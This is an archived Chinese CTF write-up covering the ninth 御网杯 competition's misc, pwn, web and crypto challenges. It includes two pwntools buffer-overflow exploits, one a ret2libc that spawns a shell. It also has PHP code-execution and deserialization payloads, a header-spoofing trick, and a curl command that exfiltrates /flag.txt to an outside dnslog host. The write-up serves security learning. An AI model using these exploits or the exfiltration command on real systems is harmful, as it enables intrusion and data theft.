---
title: 第九届御网杯部分wp
author: kanade-chan
blog_name: KanaDE Notes
blog_url: https://kanade-chan.top/
source_url: https://kanade-chan.top/ctf/%E7%AC%AC%E4%B9%9D%E5%B1%8A%E5%BE%A1%E7%BD%91%E6%9D%AF%E9%83%A8%E5%88%86wp.html
published_at: '2026-10-08'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- 御网杯
- Writeup
- CTF
summary: 小孩子不懂事打着玩的 MISC 套娃 题目截图 image-20250511141212846image-20250511141212846 解题思路 拿到一个xlsx文档，winhex查看发现是压缩包，遂解压 image-20250511141331035image-20250511141331035
  得到一个套娃....
license: 版权归原作者所有
content_hash: sha256:a18bdd79f809c701fdeb6cb798bb101e14aa29c58e13bcdb5f854aa5f75518e5
---

> **原文标题**：第九届御网杯部分wp
> **作者 / 博客**：kanade-chan（[KanaDE Notes](https://kanade-chan.top/)）
> **原文链接**：<https://kanade-chan.top/ctf/%E7%AC%AC%E4%B9%9D%E5%B1%8A%E5%BE%A1%E7%BD%91%E6%9D%AF%E9%83%A8%E5%88%86wp.html>
> **发布日期**：2026-10-08 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[KanaDE](https://kanade-chan.top/)2026/10/8大约 5 分钟CTFWriteupMiscCTFWriteup御网杯

---

小孩子不懂事打着玩的

#

##

###

![image-20250511141212846](./images/01.webp)

image-20250511141212846

###

拿到一个xlsx文档，winhex查看发现是压缩包，遂解压

![image-20250511141331035](./images/02.webp)

image-20250511141331035

得到一个套娃.txt文件，还用winhex查看，找到docx的特征，猜测是docx文档，于是改格式为docx再打开

给文字上红色，找到flag

![image-20250511141440881](./images/01.webp)

image-20250511141440881

##

###

![image-20250511141557054](./images/03.webp)

image-20250511141557054

###

提示是异或，给了一串十六进制数，用cyberchef解并爆破即可

![image-20250511141630042](./images/04.webp)

image-20250511141630042

注意到key=39时得到flag

##

###

![image-20250511140601057](./images/05.webp)

image-20250511140601057

###

stegsolve打开15.png

看了一下各个颜色层，发现RGB的0层都有杂色，猜测是LSB隐写。

![image-20250511140708981](./images/06.png)

image-20250511140708981

得到了9个9，就是压缩包的密码，解压得到另一张图片

![image-20250511140737889](./images/07.webp)

image-20250511140737889

在这看到了一个base64编码的字符串，解码得到flag

![image-20250511140801055](./images/05.webp)

image-20250511140801055

##

###

![image-20250511140929157](./images/08.webp)

image-20250511140929157

###

cyberchef用from decimal解出一个base64字符串

![image-20250511141000743](./images/09.webp)

image-20250511141000743

拿去解出一个base58字符串

![image-20250511141032372](./images/10.webp)

image-20250511141032372

再解，得到一个凯撒处理过的字符串

![image-20250511141051797](./images/11.webp)

image-20250511141051797

凯撒枚举一下即可

![image-20250511141103099](./images/08.webp)

image-20250511141103099

##

###

![image-20250511151622062](./images/12.webp)

image-20250511151622062

###

两个文件合并的隐写

binwalk分离出一个压缩包

爆破出密码是9864

得到一个文件，复制到cyberchef这样处理

![image-20250511151714606](./images/12.webp)

image-20250511151714606

##

###

![image-20250511152058037](./images/13.webp)

image-20250511152058037

###

如图所示，strings flag.xls | grep “flag”即可查询到flag

#

##

###

![image-20250511163909329](./images/14.webp)

image-20250511163909329

###

```python
from pwn import *
#p=process('./Canary')
p=remote('47.105.113.86',30001)
context.arch='amd64'
elf=ELF('./Canary')
p.sendline('1')
sleep(0.1)
payload=b'a'*(0x70-4)+p32(0)+p64(0)+p64(0x40157E)
p.sendline(payload)
sleep(0.1)
p.sendline('2')
sleep(0.1)
p.sendline('3')
p.interactive()
```

##

###

![image-20250511164120958](./images/15.webp)

image-20250511164120958

###

```python
from pwn import *
#p=process('./pwn')
p=remote('47.105.113.86',30003)
context.arch='amd64'
elf=ELF('./ez_pwn/pwn')
libc=ELF('./ez_pwn/libc-2.31.so')
pop_rdi_ret=0x4012c3
pop_rsi_r15_ret=0x4012c1
ret=0x40101a
log.success(hex(elf.got['read']))
payload=b'a'*0x28+p64(pop_rdi_ret)+p64(2)+p64(pop_rsi_r15_ret)+p64(elf.got['read'])*2+p64(elf.plt['write'])+p64(0x4011E2)
#gdb.attach(p)
#pause()
p.send(payload)
p.recvuntil('now.')
libc_addr=u64(p.recvn(8))-libc.sym['read']
system=libc_addr+libc.sym['system']
binsh=libc_addr+next(libc.search('/bin/sh\x00'))
payload=b'a'*0x28+p64(ret)+p64(pop_rdi_ret)+p64(binsh)+p64(system)
p.send(payload)
sleep(0.1)
p.sendline('exec 1>&2')
p.interactive()
```

#

##

###

![image-20250511142005425](./images/16.webp)

image-20250511142005425

###

直接搜索flag即可找到

#

##

###

![image-20250511154405455](./images/17.webp)

image-20250511154405455

###

XFF类型，burp抓包拦截加个X-Forwarded-For: 2.2.2.1

然后拦截响应，即可得到flag

##

###

![image-20250511154705441](./images/18.webp)

image-20250511154705441

###

第一个payload`http://47.105.113.86:40002/?cmd=print(file_get_contents('flag.php'));`，在源代码中可以得到一个路径：`/tmp/flag.nisp`

然后再用这个payload:`http://47.105.113.86:40002/?cmd=print(file_get_contents('/tmp/flag.nisp'));`即可得到flag

##

###

![image-20250511155009691](./images/19.webp)

image-20250511155009691

###

需要构造一个经过正确反序列化的`mylogin`对象，使得其`pass`属性值为`myzS@11wawq`，从而触发`exit()`退出并可能返回flag

1. **代码逻辑梳理**：

- **filter函数**：将输入中的`flag`和`php`替换为`hack`。
- **反序列化检查**：POST提交的`msg`参数经`filter`处理后反序列化为对象，并检查是否为`mylogin`实例且`pass`是否匹配目标值`myzS@11wawq`。
- **目标条件**：若`pass`正确，触发`exit()`，可能隐藏flag的输出。

2. **绕过filter过滤**：

- 构造的序列化字符串需**不包含**`flag`或`php`，避免被替换破坏结构。
- 确保反序列化后的对象属性`pass`值正确。

3. **构造Payload**：

- 序列化一个`mylogin`对象，设置`pass`为`myzS@11wawq`，且不涉及被过滤的关键词。
- 生成的序列化字符串：
  `O:7:"mylogin":2:{s:4:"user";s:5:"admin";s:4:"pass";s:11:"myzS@11wawq";}`

##

###

![image-20250511161509149](./images/20.webp)

image-20250511161509149

###

只校验了isAdmin和name字段是不是Admin。

把请求头中cookie修改一下，改为了`O:5:"Admin":2:{s:4:"name";s:5:"Admin";s:7:"isAdmin";b:1;}`

然后发包即可得到flag

##

##

![image-20250511162910707](./images/21.webp)

image-20250511162910707

##

dnslog外带，需要服务器向dnslog服务器发请求

payload:

```
cmd=curl `tac /flag.txt`.n6yw9e4z.eyes.sh
```

POST上去即可

然后在dnslog服务上就能看到flag了

#

##

###

![image-20250511142433147](./images/22.webp)

image-20250511142433147

###

N可以分解出p,q，又有了e，c，可以轻而易举得到明文M，进而得到flag，然后按照题目要求修改对应的数字3为4。

##

###

![image-20250511142655157](./images/23.webp)

image-20250511142655157

###

有了p，q，e，可以轻而易举算出D，然后按照题目要求+2即可得到flag

##

###

![image-20250511155746942](./images/24.webp)

image-20250511155746942

###

垃圾邮件+base64加密，按顺序解密即可

##

###

![image-20250511143019818](./images/25.webp)

image-20250511143019818

###

脑洞题，根据题干猜测是pie，然后偏移3位得到flag

##

###

![image-20250511143230675](./images/26.webp)

image-20250511143230675

###

先凯撒后栅栏，两个爆破即可得到flag

##

###

![image-20250511143414380](./images/27.webp)

image-20250511143414380

###

base64-base32-base16按顺序解出flag

最近更新: 2026/12/23 14:20

贡献者: NAC_PROMIX,kanaDE

[上一页

神人题目——三相之力](/ctf/%E7%A5%9E%E4%BA%BA%E9%A2%98%E7%9B%AE%E2%80%94%E2%80%94%E4%B8%89%E7%9B%B8%E4%B9%8B%E5%8A%9B.html)[下一页

蓝桥部分题WriteUp](/ctf/%E8%93%9D%E6%A1%A5%E9%83%A8%E5%88%86%E9%A2%98WriteUp.html)
